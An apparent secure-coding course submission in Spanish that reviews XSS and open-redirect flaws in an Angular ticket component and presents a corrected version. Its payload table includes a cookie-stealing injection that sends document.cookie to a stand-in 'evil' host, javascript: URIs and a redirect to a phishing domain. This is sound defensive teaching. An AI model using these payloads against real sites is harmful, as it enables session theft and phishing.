![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-V%20XSS-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-6%20Defensa%20Angular-green)
![Tipo](https://img.shields.io/badge/Tipo-Revisi%C3%B3n%20de%20c%C3%B3digo-informational)

# 🅰️ Objetivo 6 — Ejercicio de Defensa Angular: Sanitización y `bypassSecurityTrust`

> ℹ️ **Nota:** Entrega del **Módulo V** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 1️⃣ Puntos vulnerables y qué hace cada API

Angular **escapa por defecto** la interpolación `{{ }}` y **sanitiza** lo que va a `[innerHTML]`, `[href]`, `[src]`. El componente desactivó esas protecciones en **cuatro** puntos:

| # | Código | API y qué hace | Tipo |
|---|---|---|---|
| **A** | `bypassSecurityTrustHtml(t.message)` | Marca el HTML como "confiable" → Angular **deja de sanitizarlo** al bindear a `[innerHTML]`. Ejecuta el HTML del usuario. | Stored XSS (HTML) |
| **B** | `bypassSecurityTrustUrl(t.authorWebsite)` | Marca la URL como "confiable" → Angular **no bloquea** esquemas peligrosos (`javascript:`) en `[href]`. | Stored XSS (URL) |
| **C** | `el.nativeElement.querySelector('#title').innerHTML = t.title` | **Acceso directo al DOM**: asigna a `innerHTML` **fuera** del sistema de Angular → sin sanitización. Sink clásico de DOM XSS. | DOM XSS |
| **D** | `window.location.href = this.returnUrl` | Navega usando `returnUrl` (query param, controlado) → **open redirect** y, con `javascript:`, ejecución. | DOM XSS / Open Redirect |

### Payloads e impacto

| # | Entrada controlada | Payload | Impacto |
|---|---|---|---|
| A | `message` | `<img src=x onerror="fetch('//evil/?c='+document.cookie)">` | Robo de sesión / acciones como la víctima (ej. un admin que ve el ticket) |
| B | `authorWebsite` | `javascript:alert(document.domain)` | Ejecuta JS al hacer clic en el link |
| C | `title` | `<img src=x onerror=alert(1)>` | XSS al cargar el ticket |
| D | `returnUrl` | `javascript:alert(1)` o `//evil.com` | Ejecución / redirección a sitio de phishing |

---

## 2️⃣ Componente corregido

### `ticket-detail.component.ts`

```typescript
import { Component, OnInit } from '@angular/core';
import { ActivatedRoute, Router } from '@angular/router';
import { TicketService } from './ticket.service';

// Rutas internas permitidas para "volver"
const ALLOWED_RETURN = new Set<string>(['/', '/tickets', '/dashboard']);

@Component({
  selector: 'app-ticket-detail',
  templateUrl: './ticket-detail.component.html'
})
export class TicketDetailComponent implements OnInit {
  message = '';        // texto plano (o HTML ya saneado por el server)
  profileUrl = '';     // URL ya validada
  title = '';
  returnUrl = '/';

  constructor(
    private route: ActivatedRoute,
    private router: Router,
    private tickets: TicketService
  ) {}

  ngOnInit() {
    // returnUrl: solo rutas internas permitidas
    const rawReturn = this.route.snapshot.queryParamMap.get('returnUrl') ?? '/';
    this.returnUrl = ALLOWED_RETURN.has(rawReturn) ? rawReturn : '/';

    this.tickets.get(this.route.snapshot.params['id']).subscribe(t => {
      // (A) SIN bypass: si message es texto, se interpola; si es HTML enriquecido,
      //     [innerHTML]="t.message" deja que Angular lo sanitice (quita scripts/handlers).
      this.message = t.message;

      // (B) URL validada a http/https (si no, queda vacío y no se muestra el link)
      this.profileUrl = this.safeUrl(t.authorWebsite);

      // (C) sin acceso directo al DOM: el title va por binding en la plantilla
      this.title = t.title;
    });
  }

  private safeUrl(value: string): string {
    try {
      const u = new URL(value);
      return (u.protocol === 'http:' || u.protocol === 'https:') ? u.href : '';
    } catch { return ''; }
  }

  goBack() {
    // (D) navegación interna por el Router, no window.location con dato del usuario
    this.router.navigateByUrl(this.returnUrl);
  }
}
```

### `ticket-detail.component.html`

```html
<!-- (C) title por interpolación: Angular lo escapa -->
<h2>{{ title }}</h2>

<!-- (A) [innerHTML] SIN bypass: Angular sanitiza (quita <script>, on*, etc.) -->
<div [innerHTML]="message"></div>

<!-- (B) href validado; solo se muestra si es http/https -->
<a *ngIf="profileUrl" [href]="profileUrl" rel="noopener noreferrer nofollow">Sitio del autor</a>

<button (click)="goBack()">Volver</button>
```

> Si se necesita **más** que las etiquetas que Angular permite, lo correcto es **sanitizar en el servidor con lista blanca** (HtmlSanitizer) y mandar HTML ya seguro — nunca `bypassSecurityTrust*` con datos del usuario.

---

## 3️⃣ ¿Cuándo SÍ es legítimo `bypassSecurityTrust*`?

Solo con **contenido propio, estático y de confianza** que el desarrollador controla al 100% (p. ej. un fragmento de HTML/SVG/URL hardcodeado en el código, o generado por el sistema sin mezclar datos del usuario). Condiciones:
- El valor **no deriva** de entrada del usuario ni de datos externos.
- Es **estático** (no concatenado con variables controlables).
- Se entiende exactamente por qué se desactiva la sanitización.

En cuanto el valor toca datos del usuario, **nunca** usar bypass.

---

## 4️⃣ ¿Por qué el frontend sigue necesitando defensa en el servidor?

- Angular protege **el render en el cliente**, pero la **API .NET** puede servir esos datos a **otros clientes** (otra SPA, una app móvil, un reporte, un email, Razor server-side) que **no** tienen las protecciones de Angular → el XSS reaparece.
- El atacante puede **saltarse el frontend** y pegarle **directo a la API** (curl/Burp) con cualquier payload: el servidor debe **validar y sanitizar/codificar** igual.
- Angular es una **segunda línea** (defensa en profundidad): el server valida y sanitiza con lista blanca al guardar/servir, y Angular escapa al renderizar. Ninguna de las dos alcanza sola.
